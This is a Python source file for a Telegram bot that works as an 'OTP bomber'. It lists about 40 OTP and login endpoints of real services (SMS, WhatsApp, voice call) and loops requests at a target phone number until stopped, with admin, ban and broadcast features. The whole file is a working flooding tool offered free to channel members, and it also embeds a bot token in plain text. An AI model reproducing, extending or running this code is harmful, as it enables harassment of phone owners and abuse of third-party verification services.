#!/usr/bin/env python3
"""
ULTRA-FAST OTP BOMBER – FORCE JOIN + FREE + ADMIN + WELCOME PHOTO
ONLY REAL APIS (NO DUMMY) – FROM BOMB123.py
"""

import asyncio
import aiohttp
import json
import os
import random
import threading
import time
from datetime import datetime

import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton, ReplyKeyboardMarkup

# ================= CONFIGURATION =================
BOT_TOKEN = "8863456034:AAHn1Rl72wkB2z2SRMPrrboUdawmuSV1dGU"
ADMIN_IDS = [7551929268]   # Your Telegram user ID

WELCOME_IMAGE = "https://i.supaimg.com/2ba21236-29e8-48b3-8528-fe617f114706/37f54a42-b0e8-4bc4-91a5-ef161b88e039.png"
REQUIRED_CHANNELS = ["https://t.me/Rohitbyte"]   # Channel username (without @)

DATA_FILE = "users_data.json"
PROTECTED_FILE = "protected_numbers.json"

bombing_status = {}
bombing_count = {}

bot = telebot.TeleBot(BOT_TOKEN)

# ================= DATA HANDLERS =================
def load_data():
    if not os.path.exists(DATA_FILE):
        data = {"users": {}, "banned": []}
        save_data(data)
        return data
    with open(DATA_FILE, "r") as f:
        return json.load(f)

def save_data(data):
    with open(DATA_FILE, "w") as f:
        json.dump(data, f, indent=4)

def load_protected():
    if not os.path.exists(PROTECTED_FILE):
        return []
    with open(PROTECTED_FILE, "r") as f:
        return json.load(f)

def save_protected(protected_list):
    with open(PROTECTED_FILE, "w") as f:
        json.dump(protected_list, f, indent=4)

# ================= ADMIN CHECK =================
def is_admin(user_id):
    return user_id in ADMIN_IDS

# ================= PROTECTED NUMBERS =================
def is_protected(phone):
    return str(phone) in load_protected()

def add_protected_number(phone):
    protected = load_protected()
    if phone not in protected:
        protected.append(phone)
        save_protected(protected)
        return True
    return False

def remove_protected_number(phone):
    protected = load_protected()
    if phone in protected:
        protected.remove(phone)
        save_protected(protected)
        return True
    return False

# ================= FORCE JOIN CHECK =================
def is_joined(user_id):
    if is_admin(user_id):
        return True
    for ch in REQUIRED_CHANNELS:
        try:
            member = bot.get_chat_member(f"@{ch}", user_id)
            if member.status in ["left", "kicked"]:
                data = load_data()
                if "users" in data and str(user_id) in data["users"]:
                    if "joined" in data["users"][str(user_id)]:
                        del data["users"][str(user_id)]["joined"]
                        save_data(data)
                return False
            data = load_data()
            uid = str(user_id)
            if uid not in data["users"]:
                data["users"][uid] = {}
            data["users"][uid]["joined"] = True
            save_data(data)
            return True
        except:
            pass
    data = load_data()
    uid = str(user_id)
    if uid in data["users"] and data["users"][uid].get("joined", False):
        return True
    return False

def force_join_keyboard():
    kb = InlineKeyboardMarkup()
    for ch in REQUIRED_CHANNELS:
        kb.add(InlineKeyboardButton(f"🔗 Join @{ch}", url=f"https://t.me/{ch}"))
    kb.add(InlineKeyboardButton("✅ I've Joined", callback_data="check_join"))
    return kb

# ================= KEYBOARDS =================
def main_keyboard(user_id):
    buttons = [
        "⚔️ START BOMB", "🔴 STOP BOMB",
        "📊 MY STATS", "❓ HELP"
    ]
    if is_admin(user_id):
        buttons.append("👑 ADMIN PANEL")
    kb = ReplyKeyboardMarkup(row_width=2, resize_keyboard=True)
    kb.add(*buttons)
    return kb

def admin_panel_keyboard():
    kb = InlineKeyboardMarkup(row_width=2)
    kb.add(
        InlineKeyboardButton("📊 Stats", callback_data="admin_stats"),
        InlineKeyboardButton("👥 Users", callback_data="admin_users"),
        InlineKeyboardButton("🚫 Ban User", callback_data="admin_ban"),
        InlineKeyboardButton("✅ Unban User", callback_data="admin_unban"),
        InlineKeyboardButton("🛡️ Add Protected", callback_data="admin_addprot"),
        InlineKeyboardButton("🗑️ Remove Protected", callback_data="admin_remprot"),
        InlineKeyboardButton("📋 Protected List", callback_data="admin_protlist"),
        InlineKeyboardButton("📢 Broadcast", callback_data="admin_broadcast"),
        InlineKeyboardButton("🔙 Back", callback_data="back_main")
    )
    return kb

# ================= API_CONFIGS – 40 REAL APIS (ADDED) =================
API_CONFIGS = [
    # ==================== CALL/VOICE APIS (10) ====================
    {
        "name": "Tata Capital Voice",
        "url": "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}","isOtpViaCallAtLogin":"true"}}'
    },
    {
        "name": "1MG Voice Call",
        "url": "https://www.1mg.com/auth_api/v6/create_token",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"number":"{phone}","otp_on_call":true}}'
    },
    {
        "name": "Swiggy Voice Call",
        "url": "https://profile.swiggy.com/api/v3/app/request_call_verification",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "Flipkart Voice",
        "url": "https://www.flipkart.com/api/6/user/voice-otp/generate",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "Amazon Voice",
        "url": "https://www.amazon.in/ap/signin",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"phone={phone}&action=voice_otp"
    },
    {
        "name": "Paytm Voice",
        "url": "https://accounts.paytm.com/signin/voice-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}'
    },
    {
        "name": "Zomato Voice",
        "url": "https://www.zomato.com/php/o2_api_handler.php",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"phone={phone}&type=voice"
    },
    {
        "name": "Ola Voice",
        "url": "https://api.olacabs.com/v1/voice-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}'
    },
    {
        "name": "Uber Voice",
        "url": "https://auth.uber.com/v2/voice-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"+91{phone}"}}'
    },
    {
        "name": "MakeMyTrip Voice",
        "url": "https://www.makemytrip.com/api/4/voice-otp/generate",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}'
    },

    # ==================== WHATSAPP APIS (10) ====================
    {
        "name": "KPN WhatsApp",
        "url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND",
        "method": "POST",
        "headers": {
            "x-app-id": "66ef3594-1e51-4e15-87c5-05fc8208a20f",
            "Content-Type": "application/json"
        },
        "data": lambda phone: f'{{"notification_channel":"WHATSAPP","phone_number":{{"country_code":"+91","number":"{phone}"}}}}'
    },
    {
        "name": "Foxy WhatsApp",
        "url": "https://www.foxy.in/api/v2/users/send_otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"user":{{"phone_number":"+91{phone}"}},"via":"whatsapp"}}'
    },
    {
        "name": "Rappi WhatsApp",
        "url": "https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"country_code":"+91","phone":"{phone}"}}'
    },
    {
        "name": "Eka Care WhatsApp",
        "url": "https://auth.eka.care/auth/init",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"payload":{{"allowWhatsapp":true,"mobile":"+91{phone}"}},"type":"mobile"}}'
    },
    {
        "name": "Jockey WhatsApp",
        "url": lambda phone: f"https://www.jockey.in/apps/jotp/api/login/resend-otp/+91{phone}?whatsapp=true",
        "method": "GET",
        "headers": {},
        "data": None
    },
    {
        "name": "Stratzy WhatsApp",
        "url": "https://stratzy.in/api/web/whatsapp/sendOTP",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phoneNo":"{phone}"}}'
    },
    {
        "name": "RummyCircle WhatsApp",
        "url": "https://www.rummycircle.com/api/fl/auth/v3/getOtp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","channel":"whatsapp"}}'
    },
    {
        "name": "Cosmofeed WhatsApp",
        "url": "https://prod.api.cosmofeed.com/api/user/authenticate",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}","channel":"whatsapp"}}'
    },
    {
        "name": "Charzer WhatsApp",
        "url": "https://api.charzer.com/auth-service/send-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","channel":"whatsapp"}}'
    },
    {
        "name": "Animall WhatsApp",
        "url": "https://animall.in/zap/auth/login",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}","channel":"whatsapp"}}'
    },

    # ==================== SMS APIS (20) ====================
    {
        "name": "Lenskart SMS",
        "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phoneCode":"+91","telephone":"{phone}"}}'
    },
    {
        "name": "NoBroker SMS",
        "url": "https://www.nobroker.in/api/v3/account/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"phone={phone}&countryCode=IN"
    },
    {
        "name": "PharmEasy SMS",
        "url": "https://pharmeasy.in/api/v2/auth/send-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}'
    },
    {
        "name": "Wakefit SMS",
        "url": "https://api.wakefit.co/api/consumer-sms-otp/",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "Hungama OTP",
        "url": "https://communication.api.hungama.com/v1/communication/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobileNo":"{phone}","countryCode":"+91","appCode":"un"}}'
    },
    {
        "name": "Meru Cab SMS",
        "url": "https://merucabapp.com/api/otp/generate",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"mobile_number={phone}"
    },
    {
        "name": "Doubtnut SMS",
        "url": "https://api.doubtnut.com/v4/student/login",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone_number":"{phone}","language":"en"}}'
    },
    {
        "name": "ShipRocket SMS",
        "url": "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobileNumber":"{phone}"}}'
    },
    {
        "name": "GoKwik SMS",
        "url": "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}","country":"in"}}'
    },
    {
        "name": "Snapmint SMS",
        "url": "https://api.snapmint.com/v1/public/sign_up",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}"}}'
    },
    {
        "name": "Khatabook SMS",
        "url": "https://api.khatabook.com/v1/auth/request-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"phone":"{phone}","app_signature":"wk+avHrHZf2"}}'
    },
    {
        "name": "Nykaa SMS",
        "url": "https://www.nykaa.com/app-api/index.php/customer/send_otp",
        "method": "POST",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "data": lambda phone: f"mobile_number={phone}&platform=ANDROID&source=sms"
    },
    {
        "name": "Rapido SMS",
        "url": "https://customer.rapido.bike/api/otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "TrulyMadly SMS",
        "url": "https://app.trulymadly.com/api/auth/mobile/v1/send-otp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","locale":"IN"}}'
    },
    {
        "name": "Apna SMS",
        "url": "https://production.apna.co/api/userprofile/v1/otp/",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","hash_type":"play_store"}}'
    },
    {
        "name": "Country Delight SMS",
        "url": "https://api.countrydelight.in/api/v1/customer/requestOtp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","platform":"Android","mode":"new_user"}}'
    },
    {
        "name": "Mpokket SMS",
        "url": "https://web-api.mpokket.in/registration/sendOtp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    },
    {
        "name": "DealShare SMS",
        "url": "https://services.dealshare.in/userservice/api/v1/user-login/send-login-code",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","hashCode":"k387IsBaTmn"}}'
    },
    {
        "name": "RummyCircle SMS",
        "url": "https://www.rummycircle.com/api/fl/auth/v3/getOtp",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}","isPlaycircle":false}}'
    },
    {
        "name": "MamaEarth SMS",
        "url": "https://auth.mamaearth.in/v1/auth/initiate-signup",
        "method": "POST",
        "headers": {"Content-Type": "application/json"},
        "data": lambda phone: f'{{"mobile":"{phone}"}}'
    }
]

# ================= NO DUMMY LOOP – ONLY REAL APIS =================
# Deduplicate
all_apis = []
seen_urls = set()
for api in API_CONFIGS:
    url_key = api["url"] if not callable(api["url"]) else "dynamic_" + api.get("name", "")
    if url_key not in seen_urls:
        seen_urls.add(url_key)
        all_apis.append(api)

print(f"✅ Loaded {len(all_apis)} REAL APIs")

# ================= BOMBING ENGINE (FROM ORIGINAL BOMB123 – WITHOUT CREDITS) =================
def make_fallback_data(phone, api_name):
    name_lower = api_name.lower()
    if "voice" in name_lower or "call" in name_lower:
        return f'{{"phone":"{phone}","otp_on_call":true}}'
    if "whatsapp" in name_lower:
        return f'{{"mobile":"{phone}","channel":"whatsapp"}}'
    return f'{{"mobile":"{phone}"}}'

async def make_api_call(session, api, phone):
    try:
        url = api["url"]
        if callable(api["url"]):
            url = api["url"](phone)
        elif "{phone}" in url:
            url = url.format(phone=phone)

        headers = api["headers"].copy() if "headers" in api else {}
        headers["User-Agent"] = "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36"
        method = api["method"]

        data = None
        if api.get("data") and callable(api["data"]):
            data = api["data"](phone)
        elif api.get("data") and isinstance(api["data"], str):
            data = api["data"].format(phone=phone)
        else:
            data = make_fallback_data(phone, api.get("name", "unknown"))

        if method.upper() == "POST":
            async with session.post(url, headers=headers, data=data, timeout=2) as resp:
                return resp.status if resp.status < 500 else None
        else:
            async with session.get(url, headers=headers, timeout=2) as resp:
                return resp.status if resp.status < 500 else None
    except Exception:
        return None

async def run_bomber(chat_id, phone):
    if is_protected(phone):
        bot.send_message(chat_id, "⚠️ This number is PROTECTED!")
        bombing_status[chat_id] = False
        return

    if bombing_status.get(chat_id, False):
        bot.send_message(chat_id, "❌ Bombing already active! Use /stop first.")
        return

    bombing_status[chat_id] = True
    bombing_count[chat_id] = 0

    msg = bot.send_message(chat_id, f"⚔️ **BOMBING STARTED**\n📱 Target: `{phone}`\n🔁 Press /stop to halt")

    sms_count = call_count = whatsapp_count = 0
    total_sent = 0
    last_update = time.time()

    connector = aiohttp.TCPConnector(limit=5000, limit_per_host=2000)
    timeout = aiohttp.ClientTimeout(total=2)

    async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
        while bombing_status.get(chat_id, True):
            batch_size = min(500, len(all_apis))
            for i in range(0, len(all_apis), batch_size):
                if not bombing_status.get(chat_id, True):
                    break
                batch = all_apis[i:i+batch_size]
                tasks = [make_api_call(session, api, phone) for api in batch]
                results = await asyncio.gather(*tasks, return_exceptions=True)
                
                for status, api in zip(results, batch):
                    if isinstance(status, int) and 200 <= status < 400:
                        total_sent += 1
                        name_lower = api.get("name", "").lower()
                        if "voice" in name_lower or "call" in name_lower:
                            call_count += 1
                        elif "whatsapp" in name_lower:
                            whatsapp_count += 1
                        else:
                            sms_count += 1
                
                bombing_count[chat_id] = total_sent

            now = time.time()
            if now - last_update >= 2:
                last_update = now
                try:
                    bot.edit_message_text(
                        f"⚔️ **BOMBING ACTIVE**\n"
                        f"📱 Target: `{phone}`\n"
                        f"📨 SMS: {sms_count}\n"
                        f"📞 Calls: {call_count}\n"
                        f"📱 WA: {whatsapp_count}\n"
                        f"🔄 Total: {total_sent}\n\n"
                        f"🔴 /stop to halt",
                        chat_id, msg.message_id, parse_mode="Markdown"
                    )
                except:
                    pass

            await asyncio.sleep(0.1)

    bot.edit_message_text(
        f"✅ **BOMBING STOPPED**\n"
        f"📱 Target: `{phone}`\n"
        f"📨 SMS: {sms_count}\n"
        f"📞 Calls: {call_count}\n"
        f"📱 WA: {whatsapp_count}\n"
        f"🔄 Total: {total_sent}\n\n"
        f"🟢 Use /bomb to start again",
        chat_id, msg.message_id, parse_mode="Markdown"
    )
    bombing_status[chat_id] = False

# ================= TELEGRAM COMMANDS =================

# ---------- START ----------
@bot.message_handler(commands=['start'])
def start_cmd(message):
    user_id = message.chat.id
    data = load_data()
    if str(user_id) in data.get("banned", []):
        bot.send_message(user_id, "🚫 You are banned!")
        return

    # --- WELCOME PHOTO ---
    caption = (
        "🌟 *WELCOME TO ROHIT BOMBER* 🌟\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "🔥 *Rohit bomber Ghar Ke Aaye* 😈🔥\n"
        "💥 *Prepare for Unlimited OTP Bombing* 💥\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "👑 *Admin:* @RohitSecurebyte\n"
        "⚡ *Power: 100% Real APIs*\n"
        "💸 *Completely FREE & Unlimited*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "_Click 'I've Joined' after joining channel_"
    )
    bot.send_photo(user_id, WELCOME_IMAGE, caption=caption, parse_mode="Markdown")

    # --- FORCE JOIN CHECK ---
    if not is_joined(user_id):
        bot.send_message(
            user_id,
            "🔒 *Please join our channel first!*",
            reply_markup=force_join_keyboard(),
            parse_mode="Markdown"
        )
        return

    # --- MAIN MENU ---
    bot.send_message(user_id, "👇 *Choose an option:*", reply_markup=main_keyboard(user_id), parse_mode="Markdown")

@bot.callback_query_handler(func=lambda call: call.data == "check_join")
def check_join_callback(call):
    user_id = call.message.chat.id
    data = load_data()
    uid = str(user_id)
    if uid not in data["users"]:
        data["users"][uid] = {}
    data["users"][uid]["joined"] = True
    save_data(data)

    if is_joined(user_id):
        bot.answer_callback_query(call.id, "✅ Joined! Enjoy the bot.")
        caption = (
            "🌟 *WELCOME TO ROHIT BOMBER* 🌟\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🔥 *Rohit bomber Ghar Ke Aaye* 😈🔥\n"
            "💥 *Prepare for Unlimited OTP Bombing* 💥\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "👑 *Admin:* @RohitSecurebyte\n"
            "⚡ *Power: 100% Real APIs*\n"
            "💸 *Completely FREE & Unlimited*\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
        )
        bot.send_photo(user_id, WELCOME_IMAGE, caption=caption, parse_mode="Markdown")
        bot.send_message(user_id, "👇 *Choose an option:*", reply_markup=main_keyboard(user_id), parse_mode="Markdown")
        try:
            bot.delete_message(user_id, call.message.message_id)
        except:
            pass
    else:
        bot.answer_callback_query(call.id, "❌ Please join the channel first!", show_alert=True)

# ---------- BOMB ----------
@bot.message_handler(commands=['bomb'])
def bomb_cmd(message):
    user_id = message.chat.id
    if not is_joined(user_id):
        start_cmd(message)
        return

    bot.send_message(user_id, "📱 Send 10-digit phone number:")
    bot.register_next_step_handler(message, start_bombing)

def start_bombing(message):
    phone = message.text.strip()
    if not phone.isdigit() or len(phone) != 10:
        bot.send_message(message.chat.id, "❌ Invalid! Send 10-digit number:")
        bot.register_next_step_handler(message, start_bombing)
        return
    
    def run():
        asyncio.run(run_bomber(message.chat.id, phone))
    threading.Thread(target=run, daemon=True).start()

# ---------- STOP ----------
@bot.message_handler(commands=['stop'])
def stop_cmd(message):
    user_id = message.chat.id
    if bombing_status.get(user_id, False):
        bombing_status[user_id] = False
        bot.send_message(user_id, "⏹️ Bombing stopped.")
    else:
        bot.send_message(user_id, "❌ No active bombing.")

# ---------- STATS (user) ----------
@bot.message_handler(commands=['stats'])
def stats_cmd_user(message):
    user_id = message.chat.id
    if not is_joined(user_id):
        start_cmd(message)
        return
    total = bombing_count.get(user_id, 0)
    bot.send_message(
        user_id,
        f"📊 **Your activity**\n"
        f"Attacks sent: {total}\n"
        f"(since bot start)"
    )

# ---------- HELP ----------
@bot.message_handler(commands=['help'])
def help_cmd(message):
    user_id = message.chat.id
    if not is_joined(user_id):
        start_cmd(message)
        return
    bot.send_message(
        user_id,
        f"📖 **HELP**\n\n"
        f"⚔️ /bomb – Start free bombing\n"
        f"🔴 /stop – Stop bombing\n"
        f"📊 /stats – Your stats\n"
        f"👑 /admin – Admin panel (admins only)\n\n"
        f"🔒 Must join @{', @'.join(REQUIRED_CHANNELS)} to use.",
        parse_mode="Markdown"
    )

# ---------- ADMIN COMMANDS ----------
@bot.message_handler(commands=['admin'])
def admin_cmd(message):
    user_id = message.chat.id
    if not is_admin(user_id):
        bot.send_message(user_id, "❌ You are not an admin.")
        return
    bot.send_message(
        user_id,
        "👑 **Admin Panel** – choose an action:",
        reply_markup=admin_panel_keyboard()
    )

@bot.callback_query_handler(func=lambda call: call.data.startswith("admin_") or call.data == "back_main")
def admin_callbacks(call):
    user_id = call.message.chat.id
    if not is_admin(user_id):
        bot.answer_callback_query(call.id, "❌ Not admin", show_alert=True)
        return
    data = call.data

    if data == "admin_stats":
        data_all = load_data()
        total_users = len(data_all["users"])
        banned = len(data_all.get("banned", []))
        protected = len(load_protected())
        bot.answer_callback_query(call.id)
        bot.send_message(
            user_id,
            f"📊 **BOT STATS**\n"
            f"👥 Users: {total_users}\n"
            f"🚫 Banned: {banned}\n"
            f"🛡️ Protected: {protected}\n"
            f"📡 APIs: {len(all_apis)}"
        )

    elif data == "admin_users":
        data_all = load_data()
        users = list(data_all["users"].keys())[:30]
        text = "👥 **Recent Users**\n" + "\n".join(users)
        bot.send_message(user_id, text)

    elif data == "admin_ban":
        bot.answer_callback_query(call.id)
        bot.send_message(user_id, "🚫 Send user ID to ban:")
        bot.register_next_step_handler(call.message, ban_user_step)

    elif data == "admin_unban":
        bot.answer_callback_query(call.id)
        bot.send_message(user_id, "✅ Send user ID to unban:")
        bot.register_next_step_handler(call.message, unban_user_step)

    elif data == "admin_addprot":
        bot.answer_callback_query(call.id)
        bot.send_message(user_id, "🛡️ Send 10-digit number to protect:")
        bot.register_next_step_handler(call.message, add_protected_step)

    elif data == "admin_remprot":
        bot.answer_callback_query(call.id)
        bot.send_message(user_id, "🗑️ Send 10-digit number to unprotect:")
        bot.register_next_step_handler(call.message, remove_protected_step)

    elif data == "admin_protlist":
        protected = load_protected()
        if protected:
            bot.send_message(user_id, "🛡️ **Protected Numbers**\n" + "\n".join(protected))
        else:
            bot.send_message(user_id, "📭 No protected numbers.")

    elif data == "admin_broadcast":
        bot.answer_callback_query(call.id)
        bot.send_message(user_id, "📢 Send broadcast message:")
        bot.register_next_step_handler(call.message, broadcast_step)

    elif data == "back_main":
        bot.answer_callback_query(call.id)
        start_cmd(call.message)

# Step handlers for admin actions
def ban_user_step(message):
    uid = message.text.strip()
    data = load_data()
    if "banned" not in data:
        data["banned"] = []
    if uid not in data["banned"]:
        data["banned"].append(uid)
        save_data(data)
        bot.send_message(message.chat.id, f"✅ Banned {uid}")
    else:
        bot.send_message(message.chat.id, "Already banned.")

def unban_user_step(message):
    uid = message.text.strip()
    data = load_data()
    if "banned" in data and uid in data["banned"]:
        data["banned"].remove(uid)
        save_data(data)
        bot.send_message(message.chat.id, f"✅ Unbanned {uid}")
    else:
        bot.send_message(message.chat.id, "Not banned.")

def add_protected_step(message):
    phone = message.text.strip()
    if phone.isdigit() and len(phone) == 10:
        if add_protected_number(phone):
            bot.send_message(message.chat.id, f"✅ {phone} protected.")
        else:
            bot.send_message(message.chat.id, f"⚠️ Already protected.")
    else:
        bot.send_message(message.chat.id, "❌ Invalid number.")

def remove_protected_step(message):
    phone = message.text.strip()
    if phone.isdigit() and len(phone) == 10:
        if remove_protected_number(phone):
            bot.send_message(message.chat.id, f"✅ {phone} unprotected.")
        else:
            bot.send_message(message.chat.id, f"⚠️ Not protected.")
    else:
        bot.send_message(message.chat.id, "❌ Invalid number.")

def broadcast_step(message):
    msg = message.text
    data = load_data()
    sent = 0
    for uid in data["users"]:
        try:
            bot.send_message(int(uid), f"📢 **BROADCAST**\n\n{msg}", parse_mode="Markdown")
            sent += 1
            time.sleep(0.05)
        except:
            pass
    bot.send_message(message.chat.id, f"✅ Broadcast sent to {sent} users.")

# ---------- BUTTON HANDLERS ----------
@bot.message_handler(func=lambda m: True)
def handle_buttons(message):
    text = message.text
    user_id = message.chat.id

    if text == "⚔️ START BOMB":
        bomb_cmd(message)
    elif text == "🔴 STOP BOMB":
        stop_cmd(message)
    elif text == "📊 MY STATS":
        stats_cmd_user(message)
    elif text == "❓ HELP":
        help_cmd(message)
    elif text == "👑 ADMIN PANEL" and is_admin(user_id):
        admin_cmd(message)
    else:
        if not is_joined(user_id):
            start_cmd(message)

# ========== RUN ==========
if __name__ == "__main__":
    print("=" * 50)
    print("🔥 ULTRA-FAST OTP BOMBER – ONLY REAL APIS (NO DUMMY)")
    print(f"✅ Loaded {len(all_apis)} REAL APIs")
    print(f"👑 Admins: {ADMIN_IDS}")
    print(f"🔒 Required channels: {REQUIRED_CHANNELS}")
    print("=" * 50)
    try:
        bot.remove_webhook()
    except:
        pass
    bot.infinity_polling()